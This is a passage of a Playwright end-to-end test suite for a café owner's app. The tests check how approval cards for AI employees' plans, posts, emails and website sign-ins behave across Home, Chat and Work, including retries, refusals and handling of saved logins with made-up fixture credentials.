  const stack = page.locator(".deck");
  await expect(stack.locator(".decision-top")).toContainText(/1 of \d/);
  const cards = Number((await stack.locator(".decision-top").textContent()).match(/1 of (\d)/)[1]);
  expect(cards).toBeGreaterThanOrEqual(3);
  await expect(page.locator(".lede")).toContainText(cards + " decisions need you");
  const ask = await bringUp(stack, checked.doing);
  for (const text of ["Did Pat do this?", "24", "samosas, goal was 20", "Pat hasn’t replied yet"]) await expect(ask).toContainText(text);
  await expect(stack.locator(".decision:visible")).toHaveCount(1);
  // One stack: the owner's questions and plans together, one in view, with how many there are and a way to the next.
  await expect(page.locator(".deck")).toHaveCount(1);
  // The cards behind show a clear edge above the front one, however tall it is.
  const edge = async name => { const box = await stack.locator(name).boundingBox(); return box.y; };
  const [front, behind, last] = [await edge(".decision:visible"), await edge(".g1"), await edge(".g2")];
  expect(front - behind).toBeGreaterThanOrEqual(12);
  expect(behind - last).toBeGreaterThanOrEqual(12);
  await expect(page.locator(".lede")).toContainText(/[3-9] decisions need you/);
  await noHorizontalScroll(page);
  await ask.scrollIntoViewIfNeeded();
  await capture(page, "plans-home", testInfo);
  await ask.getByRole("button", { name: "Yes, it was done", exact: true }).click();
  expect(actions).toEqual([{ id: checked.id, revision: 2, action: "observed" }]);
  // The next one takes its place, and the owner changes its goal and dates before saying yes.
  await expect(ask).toHaveCount(0);
  const review = await bringUp(stack, plan.doing);
  await expect(review).toContainText(plan.problem, { timeout: 15_000 });
  await review.getByText("Change goal").click();
  await review.getByLabel("Number (pastries)").fill("8");
  await review.getByLabel("Last day").fill(year + "-04-02");
  await review.getByRole("button", { name: "Approve", exact: true }).click();
  await expect(review.getByRole("alert")).toContainText("in order");
  expect(actions).toHaveLength(1);
  await review.getByLabel("Last day").fill(year + "-04-08");
  await noHorizontalScroll(page);
  await capture(page, "plan-edit", testInfo);
  await review.getByRole("button", { name: "Approve", exact: true }).click();
  await expect(review).toHaveCount(0);
  expect(actions[1]).toEqual({ id: plan.id, revision: 2, action: "accept", goal: { direction: "at_least", target: 8, period: { from: year + "-04-03", through: year + "-04-08" } } });
  // One whose dates have passed asks for new ones before it can be approved.
  const old = await bringUp(stack, late.doing);
  await old.getByRole("button", { name: "Approve", exact: true }).click();
  await expect(old.getByRole("alert")).toContainText("Choose new dates first.");
  expect(actions).toHaveLength(2);
  await old.getByLabel("First day").fill(year + "-05-01");
  await old.getByLabel("Last day").fill(year + "-05-02");
  await old.getByRole("button", { name: "Approve", exact: true }).click();
  await expect(old).toHaveCount(0);
  expect(actions[2].goal).toEqual({ direction: "at_least", target: 7, period: { from: year + "-05-01", through: year + "-05-02" } });
  // Plans that could not be read are never reported as nothing to do.
  unread = true;
  await page.goto(url() + "/#home");
  await page.reload();
  await expect(page.locator(".lede")).toContainText(/may be/, { timeout: 30000 });
  await expect(page.locator(".lede")).not.toContainText(/caught up|Everything else is handled/);
  await page.unrouteAll({ behavior: "wait" });
});

test("the owner's own words about a plan go to its employee and decide nothing; the app resends what failed, and only a refusal brings the card back", async ({ page }, testInfo) => {
  let known; const luna = new Promise(resolve => { known = resolve; });
  const actions = [], settled = [], key = "plan:" + shelfPlan.id + "/1";
  let failing = true, refused = false, status = "in_progress";
  const work = (catalog, id) => catalog.conversations.find(c => c.kind === "work" && c.employee.id === id) ?? catalog.conversations.find(c => c.employee.id === id);
  await page.route("**/cafe-knowledge?brief=1", async route => route.fulfill({ json: { plans: [{ ...shelfPlan, employeeId: await luna }], entries: [], timeZone: "UTC" } }));
  await page.route("**/api/managed-conversations", async route => {
    const response = await route.fetch(), catalog = await response.json(), id = catalog.conversations.find(c => c.employee.name === "Luna").employee.id;
    known(id);
    await route.fulfill({ json: { ...catalog, conversations: catalog.conversations.map(c => ({ ...c, ownerActions: { approvals: [], requests: [] },
      ...(c === work(catalog, id) ? { status, lastActiveAt: Math.ceil(Date.now() / 1000) } : {}) })),
      questions: settled.map(settledAt => ({ conversationId: key, callId: key, key, employeeId: id, askedAt: settledAt - 1000, settledAt, reminders: 0, session: work(catalog, id).id })) } });
  });
  await page.route("**/cafe-knowledge/decision", async route => {
    actions.push(route.request().postDataJSON());
    // The card answers before the server does.
    await new Promise(resolve => setTimeout(resolve, 1800));
    // First the app fails, for as long as the test says; then the plan has changed; then it is saved.
    if (failing) return route.fulfill({ status: 503, json: { error: "The workforce service could not complete this operation." } });
    if (!refused) { refused = true; return route.fulfill({ status: 409, json: { error: "This plan changed while you were writing." } }); }
    settled.push(Date.now());
    return route.fulfill({ json: { id: shelfPlan.id, revision: 1 } });
  });
  await signIn(page);
  await page.goto(url() + "/#home");
  const card = page.locator(".deck .decision"), line = card.getByRole("textbox"), send = card.getByRole("button", { name: "Send note", exact: true });
  await expect(card).toContainText("Put a second pickup shelf by the door?");
  // Shift+Enter starts a new line and Enter sends, as in the message box.
  await line.fill("Can we try it");
  await line.press("Shift+Enter");
  await expect(line).toHaveValue("Can we try it\n");
  await line.fill("Can we try it by the window?");
  await line.press("Enter");
  await expect(card.locator(".decision-said")).toContainText("Sent to Luna", { timeout: 500 });
  // It leaves without waiting for the server. While the app fails it sends the same words again by itself, says so after a
  // while, and asks nobody again, on Home or in Work.
  await expect(card).toBeHidden({ timeout: 1700 });
  await expect(page.locator(".home").getByRole("status").filter({ hasText: "Still sending your answer to Luna. There is nothing for you to do." })).toBeVisible({ timeout: 15_000 });
  expect(actions.length).toBeGreaterThan(1);
  await expect(page.locator(".deck .decision:visible")).toHaveCount(0);
  await capture(page, "still-sending", testInfo);
  // Something really changed: the same card is back, with the words and the reason.
  failing = false;
  await expect(card.getByRole("alert")).toContainText("This plan changed while you were writing.", { timeout: 45_000 });
  await expect(line).toHaveValue("Can we try it by the window?");
  await noHorizontalScroll(page);
  await capture(page, "decision-came-back", testInfo);
  await send.click();
  await expect(page.locator(".deck")).toHaveCount(0);
  expect(new Set(actions.map(action => JSON.stringify(action))).size).toBe(1);
  expect(actions[0]).toEqual({ id: shelfPlan.id, revision: 1, action: "reply", note: "Can we try it by the window?" });
  // It waits for Luna now, not for the owner. The owner can still decide it in Work.
  await page.goto(url() + "/#work");
  const plans = page.getByRole("region", { name: "Plans" });
  await expect(plans.locator("summary")).toContainText("With Luna", { timeout: 20_000 });
  await expect(page.getByRole("region", { name: "Needs you" })).toHaveCount(0);
  await plans.locator("summary").click();
  await expect(plans.getByRole("button", { name: "Approve", exact: true })).toBeVisible();
  await noHorizontalScroll(page);
  await capture(page, "plan-with-employee", testInfo);
  // Luna finished with what the owner wrote and left the plan as it was: it is the owner's to decide again, with a way to her answer.
  const move = () => page.evaluate(() => window.dispatchEvent(new Event("online")));
  await page.route(/managed-conversations\?activity/, route => route.fulfill({ json: { activity: "moved" } }));
  // Waiting for an approval or an answer, it is still hers.
  status = "requires_action";
  await page.goto(url() + "/#home");
  await Promise.all([page.waitForResponse(response => response.url().endsWith("/api/managed-conversations")), move()]);
  await expect(page.locator(".deck")).toHaveCount(0);
  status = "idle";
  await move();
  await expect(card).toContainText("Put a second pickup shelf by the door?", { timeout: 30_000 });
  await expect(card).toContainText("You wrote to Luna about this");
  // Written about again, and answered while the owner is on another page, it is back again.
  status = "in_progress";
  await line.fill("How wide is it?");
  await line.press("Enter");
  await expect(page.locator(".deck")).toHaveCount(0, { timeout: 15_000 });
  await page.goto(url() + "/#connections");
  status = "idle";
  await Promise.all([page.waitForResponse(response => response.url().endsWith("/api/managed-conversations")), move()]);
  await page.goto(url() + "/#home");
  await expect(card).toContainText("You wrote to Luna about this", { timeout: 30_000 });
  await capture(page, "plan-answered", testInfo);
  await card.getByRole("button", { name: "Open chat" }).click();
  await expect(page).toHaveURL(/#chat|#thread/);
  await page.unrouteAll({ behavior: "wait" });
});

test("an Instagram reply stays on the common card across reload, and the owner can ask for a change in the chat",async({page},testInfo)=>{
  await signIn(page);
  await page.route("**/api/workforce/action-preview",route=>route.fulfill({json:{places:[
    {service:"instagram",account:"@fixture",original:"Are you open?",binding:"verified-preview"}]}}));
  if(!desktop(testInfo))await page.getByRole("button",{name:/Open menu/}).click();
  await page.locator(".conv-item",{hasText:"Ready for Saturday's rush?"}).click();
  await page.getByRole("textbox",{name:/Message Luna/}).fill("Draft an Instagram reply about hours.");
  await page.locator(".aui-composer-root").getByRole("button",{name:/^Send(?: direction)?$/}).click();
  const card=page.getByRole("region",{name:/wants your yes/}).last();
  await expect(card).toContainText("Are you open?",{timeout:20000});
  await page.reload();
  await expect(card).toContainText("@fixture",{timeout:20000});
  await expect(card).toContainText("We are open today.");
  await expect(card.getByRole("button",{name:"Reply",exact:true})).toBeEnabled();
  await noHorizontalScroll(page);
  await capture(page,"instagram-reply",testInfo);
  // Answered in the chat, it waits nowhere else: Home doesn't ask for it while the answer is on its way, and only a refusal
  // brings it back there, with the reason.
  const chat=page.url(), others=page.locator(".deck");
  // Home draws the card in view, so every card of the stack is looked at. Without another decision there is no stack.
  const onHome=async count=>{
    await expect(page.locator(".lede")).toContainText(/decisions? needs? you|caught up/,{timeout:20000});
    const reply=await others.count()?await bringUp(others,"We are open today."):planCard(others,"We are open today.");
    await expect(reply).toHaveCount(count);
  };
  let refuse,saw; const refused=new Promise(resolve=>{refuse=resolve;}), sent=new Promise(resolve=>{saw=resolve;});
  await page.route("**/approvals",async route=>{ if(route.request().method()!=="POST")return route.fallback();
    saw(); await refused; await route.fulfill({status:409,json:{error:"This reply changed while you were writing."}}); });
  await page.goto(url()+"/#home");
  await expect(others).toBeVisible({timeout:20000});
  await onHome(1);
  await page.goto(chat);
  await card.getByRole("button",{name:"Decline",exact:true}).click();
  await sent;
  await page.goto(url()+"/#home");
  await onHome(0);
  await page.waitForTimeout(1500);
  await onHome(0);
  refuse();
  await expect(()=>onHome(1)).toPass({timeout:20000});
  await expect(others.getByRole("alert")).toContainText("This reply changed while you were writing.");
  await capture(page,"chat-answer-came-back",testInfo);
  await page.unroute("**/approvals");
  await page.goto(chat);
  await expect(card.getByRole("textbox")).toBeVisible({timeout:20000});
  const response=page.waitForResponse(r=>r.url().endsWith("/approvals") && r.request().method()==="POST");
  // In the chat too, a line of the owner's own words goes to the employee and nothing is posted.
  await card.getByRole("textbox").fill("Say we close at 6 PM");
  await card.getByRole("textbox").press("Enter");
  expect((await response).ok()).toBe(true);
  expect((await response).request().postDataJSON()).toMatchObject({decision:"deny",note:"Say we close at 6 PM",requestId:expect.stringMatching(/^action:/)});
  await expect(page.getByText(/free-form|wasn’t sent|went wrong/i)).toHaveCount(0);
  await page.goto(url()+"/#home");
  await onHome(0);
});

// One card for every request, whatever the action and wherever the owner meets it (docs/owner-requests.md).
test("every kind of request shows exactly what will go out on the same card in the chat, on Home and in Work", async ({ page }, testInfo) => {
  test.setTimeout(240_000);
  await signIn(page);
  const drawings = { 1: ["#c98b5a", "M90 110h120v60a40 40 0 0 1-40 40h-40a40 40 0 0 1-40-40zM210 125h20a22 22 0 0 1 0 45h-20"], 2: ["#7a4b3a", "M150 90a60 60 0 1 0 .1 0M150 120a30 30 0 1 0 .1 0"], 3: ["#5d7d6a", "M80 200c0-70 140-70 140 0zM100 215h100"] };
  await page.route(/\/api\/workforce\/images\/a1b2c3d4-0000-4000-8000-00000000000[123]/, route => {
    const [color, drawing] = drawings[new URL(route.request().url()).pathname.at(-1)];
    return route.fulfill({ contentType: "image/svg+xml", body: `<svg xmlns="http://www.w3.org/2000/svg" width="300" height="300" viewBox="0 0 300 300"><rect width="300" height="300" fill="${color}"/><path d="${drawing}" fill="#fff6e8" stroke="#2b1c14" stroke-width="6"/></svg>` });
  });
  const accounts = { gmail: "hello@example.test", instagram: "@harborquay", facebook: "Harbor Quay" };
  await page.route("**/api/workforce/action-preview", route => {
    const { arguments: { request, services } } = route.request().postDataJSON();
    return services[0] === "aicafe" ? route.continue() : route.fulfill({ json: { places: services.map(service => ({ service, account: accounts[service], binding: "seen-" + service,
      ...(request.action === "reply" ? { original: "Can I get the gingerbread latte with oat milk?" } : {}) })) } });
  });
  const kinds = [
    { name: "post", employee: "Luna", text: "Our winter menu is here.", all: ["Can I post this on Instagram and Facebook?", "On @harborquay and Harbor Quay, everyone can see it", "Gingerbread latte, orange mocha and warm cinnamon buns, from Monday at 7 AM.", "#wintermenu #latte"] },
    { name: "email", employee: "Luna", text: "More oat milk for the winter menu", all: ["Can I send this email?", "hello@example.test", "orders@dairy.example.test", "kitchen@example.test", "Could you add two more cases to our Monday delivery?", "Please tell us if the price changes."] },
    { name: "reply", employee: "Luna", text: "The gingerbread latte is lovely with oat milk", all: ["Can I get the gingerbread latte with oat milk?", "See you soon."] },
    { name: "routine", employee: "Luna", text: "Winter menu check", all: ["compare what each winter drink sold with the week before"] },
    { name: "unknown", employee: "Leo", text: "Change the café's opening hours", all: ["Harbor Street", "7:00 AM to 4:00 PM", "8:00 AM to 5:00 PM", "December 25, January 1", "Notify guests", "No", "We open an hour later on weekends this winter.", "See you soon!"] },
  ];
  const chats = { Luna: ["Ready for Saturday's rush?", "Prepare everything for the winter menu."], Leo: ["Tuesday and Wednesday came in", "Set our winter opening hours."] };
  const openChat = async employee => {
    if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
    await page.locator(".conv-item", { hasText: chats[employee][0] }).click();
  };
  const say = async (employee, words) => {
    await page.getByRole("textbox", { name: new RegExp("Message " + employee) }).fill(words);
    await page.locator(".aui-composer-root").getByRole("button", { name: /^Send(?: direction)?$/ }).click();
  };
  const whole = async (card, { name, all }) => {
    for (const words of all) await expect(card).toContainText(words, { timeout: 20_000 });
    await expect(card.getByRole("img")).toHaveCount(name === "post" ? 3 : 0);
    if (name === "post") await expect.poll(() => card.getByRole("img").evaluateAll(images => images.every(image => image.complete && image.getBoundingClientRect().width >= 120))).toBe(true);
    await expect(card.getByRole("button", { name: "Decline", exact: true })).toBeEnabled();
    // A time is the café's own, wherever the owner reads it, and the card has the colour of who asks in every place.
    if (name === "post") await expect(card).toContainText(/Answer by .* P[SD]T/);
    const color = await card.locator('button[data-kind="allow-once"]').evaluate(button => getComputedStyle(button).backgroundColor);
    expect(color).toBe(colors[name] ??= color);
    await noHorizontalScroll(page);
  };
  const colors = {};
  const picture = async (card, name) => {
    await card.evaluate(element => element.scrollIntoView({ block: "center" }));
    await capture(page, "approval-" + name, testInfo);
  };
  for (const employee of ["Luna", "Leo"]) {
    await openChat(employee);
    await say(employee, chats[employee][1]);
    for (const kind of kinds.filter(kind => kind.employee === employee)) {
      const card = planCard(page, kind.text).last();
      await whole(card, kind);
      await picture(card, kind.name + "-chat");
    }
  }
  await page.goto(url() + "/#home");
  const stack = page.locator(".deck");
  await expect(stack).toBeVisible({ timeout: 20_000 });
  for (const kind of kinds) {
    await expect(async () => expect(await (await bringUp(stack, kind.text)).count()).toBe(1)).toPass({ timeout: 20_000 });
    const card = planCard(stack, kind.text);
    await whole(card, kind);
    await picture(card, kind.name + "-home");
  }
  await page.goto(url() + "/#work");
  for (const kind of kinds) {
    await openNeed(page, kind.text);
    const card = planCard(page.locator("section[aria-label='Needs you']"), kind.text);
    await whole(card, kind);
    await picture(card, kind.name + "-work");
  }
  // Answered where the owner is, each leaves the list. Nothing here is sent: every one is declined.
  for (const { text } of kinds) {
    await openNeed(page, text);
    const receipt = page.waitForResponse(r => r.url().endsWith("/approvals") && r.request().method() === "POST");
    await planCard(page, text).getByRole("button", { name: "Decline", exact: true }).click();
    expect((await receipt).ok()).toBe(true);
    await expect(page.locator("section[aria-label='Needs you'] :is(.decision,.lrow)", { hasText: text })).toHaveCount(0, { timeout: 20_000 });
  }
  await openChat("Luna");
  await expect(await ownerCard(page, "Routine declined")).toBeVisible();
  await say("Luna", "Show me what you decided about the winter menu.");
  await expect(page.locator("[data-slot=aui_message-text]").last()).toContainText("That is everything you decided.", { timeout: 20_000 });
  await ownerCard(page, "Post published · Our winter menu is here.");
  await ownerCard(page, "Email sent · More oat milk for the winter menu");
  await ownerCard(page, "Post published on Instagram only · Gingerbread week starts today.");
  await ownerCard(page, "Reply declined · We close at 5 PM.");
  await capture(page, "approval-answered-chat", testInfo);
  const answered = await ownerCard(page, "Our winter menu is here.");
  await answered.locator(".owner-line").click();
  await expect(answered.getByRole("img")).toHaveCount(3);
  await picture(answered, "answered-open-chat");
});

test("a website that needs the owner's login asks for it on one card that waits until it is done, in the chat, on Home and in Work", async ({ page, request }, testInfo) => {
  test.setTimeout(240_000);
  // The café computer is not here: this test stands in for its answers, and gives the employee what the app would.
  // What it does on a website is tested below, in a real browser.
  const login = { username: "orders@harborquay.test", password: "made-up pass+word 1" }, sent = [];
  let next = { signIn: "signed_in", saved: true }, saved = () => ({});
  const answer = async (session, callId, output) => {
    const native = process.env.OWNER_APP_AGENTS + "/agents/sessions/" + session;
    const asked = (await (await request.get(native)).json()).required_actions.find(action => action.call_id === callId);
    expect((await request.post(native + "/events", { data: { events: [{ type: "agent.session.input.tool_result", call_id: callId, turn_id: asked.turn_id, success: true, output: JSON.stringify(output) }] } })).ok()).toBe(true);
    return { session, turnId: asked.turn_id, callId };
  };
  // Who waits for the website, by conversation: one sign-in answers them all (answerSameSignIn in workforce.ts).
  const waiting = new Map();
  await page.route("**/api/managed-conversations/*/desktop", async route => {
    const { action, callId } = route.request().postDataJSON(), session = new URL(route.request().url()).pathname.split("/").at(-2);
    if (action.type !== "view" && action.type !== "login") sent.push(action);
    const viewer = { token: "fixture-token", scope: "fixture-scope", url: "wss://relay.invalid/ws" };
    if (action.type === "login") { waiting.set(session, callId); return route.fulfill({ json: saved() }); }
    if (action.type === "view") return route.fulfill({ json: action.lease ? { private: true, viewer } : { private: false, viewer } });
    if (action.type === "take") return route.fulfill({ json: { lease: crypto.randomUUID() } });
    if (action.type === "release") return route.fulfill({ json: { released: true, ...(action.done ? { done: true } : {}) } });
    if (action.type === "signin") {
      await new Promise(resolve => setTimeout(resolve, 1200));
      if (next.signIn !== "signed_in") return route.fulfill({ json: next });
      const output = { status: "signed_in", site: "shop.example" }, also = [];
      await answer(session, callId, output);
      for (const [other, call] of waiting) if (other !== session) also.push(await answer(other, call, output));
      waiting.clear();
      return route.fulfill({ json: { ...next, also } });
    }
    if (action.type === "decline") { await answer(session, callId, { status: "cancelled" }); return route.fulfill({ json: { declined: true } }); }
    return route.fulfill({ json: {} });
  });
  // This app runs without a café computer, so its conversations do not offer one. Here they do.
  await page.addInitScript(() => {
    const original = window.fetch.bind(window);
    window.fetch = async (input, options) => {
      const response = await original(input, options);
      if (!response.body || !response.headers.get("content-type")?.includes("text/event-stream")) return response;
      let held = "";
      const offered = text => text.replace('"history":{', '"history":{"ownerBrowser":true,');
      return new Response(response.body.pipeThrough(new TextDecoderStream()).pipeThrough(new TransformStream({
        transform(chunk, controller) { const parts = (held + chunk).split("\n\n"); held = parts.pop(); for (const part of parts) controller.enqueue(offered(part) + "\n\n"); },
        flush(controller) { if (held) controller.enqueue(offered(held)); } })).pipeThrough(new TextEncoderStream()), { status: response.status, headers: response.headers });
    };
  });
  await signIn(page);
  const thread = page.locator(".aui-thread-root"), pane = page.getByRole("complementary", { name: "Computer", exact: true });
  const openChat = async (title = "Ready for Saturday's rush?") => {
    if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
    await page.locator(".conv-item", { hasText: title }).click();
  };
  const say = async (words, employee = "Luna") => {
    await page.getByRole("textbox", { name: new RegExp("Message " + employee) }).fill(words);
    await page.locator(".aui-composer-root").getByRole("button", { name: /^Send(?: direction)?$/ }).click();
  };
  const picture = async (card, name) => {
    await card.evaluate(element => element.scrollIntoView({ block: "center" }));
    await noHorizontalScroll(page);
    await capture(page, "sign-in-" + name, testInfo);
  };
  const type = async card => {
    await card.getByLabel("Email or username").fill(login.username);
    await card.getByLabel("Password", { exact: true }).fill(login.password);
  };
  const milk = "order the milk for Saturday";
  await openChat();
  await say("Order the milk for Saturday");
  const card = thread.locator(".decision", { hasText: milk });
  await expect(card.getByRole("button", { name: "Sign in", exact: true })).toBeVisible({ timeout: 20_000 });
  // It names the website by its own address, and says who will not see the password.
  await expect(card).toContainText("Your password goes only to shop.example. Luna never sees it.");
  // It is the same card as every other decision: its yes and its no are the same two buttons. With nothing typed, the yes goes to the empty field.
  await expect(card.locator('[data-slot="tool-fallback-approval-options"] > button')).toHaveText(["Sign in", "Decline"]);
  await card.getByRole("button", { name: "Sign in", exact: true }).click();
  await expect(card.getByLabel("Email or username")).toBeFocused();
  await expect(card.getByRole("alert")).toHaveCount(0);
  await expect(card.getByRole("switch", { name: "Save securely for next time" })).toBeChecked();
  for (const name of ["Open the screen instead", "Decline"]) await expect(card.getByRole("button", { name, exact: true })).toBeVisible();
  await type(card);
  const password = card.getByLabel("Password", { exact: true });
  await expect(password).toHaveAttribute("type", "password");
  await picture(card, "typing-chat");
  await card.getByRole("button", { name: "Show password" }).click();
  await expect(password).toHaveAttribute("type", "text");
  await card.getByRole("button", { name: "Hide password" }).click();

  // The website says no: the card is back with the reason and the name, and the password is typed again.
  next = { signIn: "refused" };
  await card.getByRole("button", { name: "Sign in", exact: true }).click();
  await expect(card.getByRole("status").filter({ hasText: "Signing in…" })).toBeVisible();
  await capture(page, "sign-in-sending-chat", testInfo);
  await expect(card.getByRole("alert")).toHaveText("shop.example didn’t accept that email or password.");
  await expect(card.getByLabel("Email or username")).toHaveValue(login.username);
  await expect(password).toHaveValue("");
  await picture(card, "refused-chat");
  expect(sent.splice(0)).toEqual([{ type: "signin", ...login, save: true }]);

  // The screen is open on another device: the one card goes there too, and never offers both ways at once.
  const oneWay = async way => {
    await expect(thread.locator(".decision", { hasText: milk })).toHaveCount(1);
    await expect(card.getByLabel("Password", { exact: true })).toHaveCount(way === "form" ? 1 : 0);
    await expect(card.getByRole("button", { name: "Take over", exact: true })).toHaveCount(way === "screen" ? 1 : 0);
  };
  await oneWay("form");
  next = { locked: true };
  await type(card);
  await card.getByRole("button", { name: "Sign in", exact: true }).click();
  await expect(card.getByRole("alert")).toHaveText("You’re in control of the computer on another screen. Finish there, or take over here.");
  await oneWay("screen");
  await card.getByRole("button", { name: "Type the login here instead" }).click();
  await oneWay("form");
  await expect(card.getByRole("alert")).toHaveCount(0);
  sent.splice(0);

  // On the screen instead, and nothing done there: giving it back, or only looking, leaves the card asking.
  await card.getByRole("button", { name: "Open the screen instead", exact: true }).click();
  await expect(pane.getByText(/You're in control/)).toBeVisible();
  // While the computer is open, it has every answer, and the card behind it none.
  await oneWay("beside");
  await expect(card.getByRole("button", { name: "I’m done", exact: true })).toHaveCount(0);
  for (const name of ["I’m done", "Give control back to Luna"]) await expect(pane.getByRole("button", { name, exact: true })).toBeVisible();
  await capture(page, "sign-in-screen", testInfo);
  await pane.getByRole("button", { name: "Give control back to Luna", exact: true }).click();
  await expect(pane.getByRole("button", { name: "Take control", exact: true })).toBeVisible();
  await pane.getByRole("button", { name: desktop(testInfo) ? "Close" : "Back", exact: true }).click();
  await expect(card).toContainText("Can you sign in");
  for (const name of ["Take over", "I’m done", "Decline", "Type the login here instead"]) await expect(card.getByRole("button", { name, exact: true })).toBeVisible();
  // What went wrong before they went to the screen is behind them.
  await expect(card.getByRole("alert")).toHaveCount(0);
  await picture(card, "still-waiting-chat");
  await picture(card.getByRole("button", { name: "Decline", exact: true }), "still-waiting-answers-chat");
  expect(sent.splice(0).map(action => action.type)).toEqual(["take", "release"]);
  await card.getByRole("button", { name: "Type the login here instead" }).click();
  await expect(card.getByRole("button", { name: "Sign in", exact: true })).toBeVisible();
  // Loaded again, it is the same one card.
  await page.reload();
  await expect(card.getByRole("button", { name: "Sign in", exact: true })).toBeVisible({ timeout: 20_000 });
  await oneWay("form");
  // A colleague needs the same website. Everywhere else that is still the one card, which says who else asked.
  await openChat("Tuesday and Wednesday came in");
  await say("Order the milk for Monday", "Leo");
  const colleague = thread.locator(".decision", { hasText: "order the milk for Monday" });
  await expect(colleague.getByRole("button", { name: "Sign in", exact: true })).toBeVisible({ timeout: 20_000 });

  // The same card on Home, and in Work, where it is answered. What the website does next is said in words.
  await page.goto(url() + "/#home");
  const stack = page.locator(".deck");
  await expect(stack).toBeVisible({ timeout: 20_000 });
  await expect(async () => expect(await (await bringUp(stack, milk)).count()).toBe(1)).toPass({ timeout: 20_000 });
  const home = planCard(stack, milk);
  await expect(home).toContainText("Leo asked too");
  await expect(planCard(stack, "order the milk for Monday")).toHaveCount(0);
  await type(home);
  await picture(home, "typing-home");
  await page.goto(url() + "/#work");
  await openNeed(page, milk);
  const needs = page.locator("section[aria-label='Needs you'] :is(.decision,.lrow)"), work = planCard(page.locator("section[aria-label='Needs you']"), milk);
  await expect(needs.filter({ hasText: /order the milk/ })).toHaveCount(1);
  await type(work);
  await picture(work, "typing-work");
  next = { signIn: "elsewhere", site: "https://id.example" };
  await work.getByLabel("Password", { exact: true }).press("Enter");
  // Another website gets nothing until the owner has seen its name and presses again.
  await expect(work.getByRole("alert")).toContainText("sends you to another website to sign in. Nothing was typed there.");
  await expect(work).toContainText("Your password goes only to id.example.");
  await picture(work, "elsewhere-work");
  next = { signIn: "signed_in", saved: true };
  await work.getByRole("button", { name: "Sign in at id.example", exact: true }).click();
  // One sign-in was the answer to both.
  await expect(needs.filter({ hasText: /order the milk/ })).toHaveCount(0, { timeout: 20_000 });
  expect(sent.splice(0)).toEqual([{ type: "signin", ...login, save: true }, { type: "signin", ...login, save: true, site: "https://id.example" }]);
  await openChat();
  await picture(await ownerCard(page, "Signed in · shop.example"), "done-chat");
  await openChat("Tuesday and Wednesday came in");
  await ownerCard(page, "Signed in · shop.example");
  await openChat();
  await expect(page.locator("body")).not.toContainText(login.password);

  // A login that is saved is tried by the app first. The owner is asked only when it no longer works.
  let asked;
  saved = () => { asked ??= Date.now(); return Date.now() - asked < 4_000 ? { username: login.username, trying: true } : { username: login.username, trying: false, outcome: "refused" }; };
  await say("Order the milk for Sunday");
  const again = thread.locator(".decision", { hasText: "order the milk for Sunday" });
  await expect(again.getByRole("status").filter({ hasText: "the login you saved" })).toHaveText("Signing in with the login you saved for shop.example…", { timeout: 20_000 });
  await expect(again.getByLabel("Password", { exact: true })).toHaveCount(0);
  await picture(again, "saved-first-chat");
  await expect(again.getByRole("alert")).toHaveText("shop.example didn’t accept the saved login. Type the one that works now.", { timeout: 15_000 });
  await expect(again.getByLabel("Email or username")).toHaveValue(login.username);
  await picture(again, "saved-refused-chat");
  await again.getByRole("button", { name: "Decline", exact: true }).click();
  await ownerCard(page, "Computer request closed");
  expect(sent.map(action => action.type)).toEqual(["decline"]);
});

test("Connections shows which websites have a saved login, takes a new password for one and asks before deleting it", async ({ page }, testInfo) => {
  await signIn(page);
  const id = "00000000-0000-4000-8000-0000000000b1", sent = [];
  let logins = [{ id, site: "https://shop.example", username: "orders@harborquay.test", refused: true }, { id: id.replace("b1", "b2"), site: "https://id.example", username: "harborquay", refused: false }];
  await page.route("**/api/workspace/logins", route => {
    const method = route.request().method(), body = method === "GET" ? undefined : route.request().postDataJSON();
    if (body) sent.push([method, body]);
    if (method === "POST") logins = logins.map(login => login.id === body.id ? { ...login, username: body.username, refused: false } : login);
    if (method === "DELETE") logins = logins.filter(login => login.id !== body.id);
    return route.fulfill({ json: { logins } });
  });
  await page.goto(url() + "/#connections");
  const list = page.getByRole("region", { name: "Website logins" }), panel = page.locator("aside.panel"), sure = page.getByRole("alertdialog");
  await expect(list.getByRole("button")).toHaveCount(2, { timeout: 20_000 });
  await expect(list.getByRole("button", { name: /shop\.example/ })).toContainText("Didn’t work");
  await list.scrollIntoViewIfNeeded();
  await noHorizontalScroll(page);
  await capture(page, "website-logins", testInfo);
  await list.getByRole("button", { name: /shop\.example/ }).click();
  await expect(panel.locator(".kv")).toContainText("Nobody can see the password.");
  await expect(panel.getByLabel("Email or username")).toHaveValue("orders@harborquay.test");
  await expect(panel.getByLabel("Password", { exact: true })).toHaveValue("");
  await expect(panel.getByRole("button", { name: "Save", exact: true })).toBeDisabled();
  await panel.getByLabel("Password", { exact: true }).fill("made-up new one 2");
  await noHorizontalScroll(page);
  await capture(page, "website-login", testInfo);
  await panel.getByRole("button", { name: "Save", exact: true }).click();
  await expect(panel.locator(".kv")).toContainText("Saved");
  await expect(panel.getByLabel("Password", { exact: true })).toHaveValue("");
  await panel.getByRole("button", { name: "Delete login" }).click();
  await expect(sure).toContainText("Delete the login for shop.example?");
  await capture(page, "website-login-are-you-sure", testInfo);
  await sure.getByRole("button", { name: "Keep it" }).click();
  expect(sent).toEqual([["POST", { id, username: "orders@harborquay.test", password: "made-up new one 2" }]]);
  await panel.getByRole("button", { name: "Delete login" }).click();
  await sure.getByRole("button", { name: "Delete", exact: true }).click();
  await expect(list.getByRole("button")).toHaveCount(1);
  expect(sent.at(-1)).toEqual(["DELETE", { id }]);
});

// The café computer's own steps on a website (signInto in src/integration/desktop/browser.mjs), in a real browser. Every
// website here is made up and answered by the test, so nothing leaves it.
const shop = "https://shop.example";
const loginFields = `<label>Email <input name="email" type="email"></label><label>Password <input name="password" type="password"></label>`;
const orders = `<h1>Orders</h1><a href="/account/logout">Sign out</a>`;
const loginPage = (extra = "") => `<title>Sign in</title><form method="post" action="/session">${loginFields}<button>Sign in</button></form>${extra}`;
/** Opens `sites` for signInto, and keeps every request that reached one of them. */
async function onWebsites(browser, sites, work) {
  const { signInto } = await import("../../src/integration/desktop/browser.mjs");
  const context = await browser.newContext(), reached = [];
  const login = { username: "orders@harborquay.test", password: "made-up pass+word/1" };
  await context.route("**/*", route => {
    const request = route.request(), at = new URL(request.url()), page = sites[at.origin + at.pathname];
    reached.push({ origin: at.origin, url: request.url(), body: request.postData() ?? "" });
    const answer = typeof page === "function" ? page({ body: new URLSearchParams(request.postData() ?? ""), at }) : page;
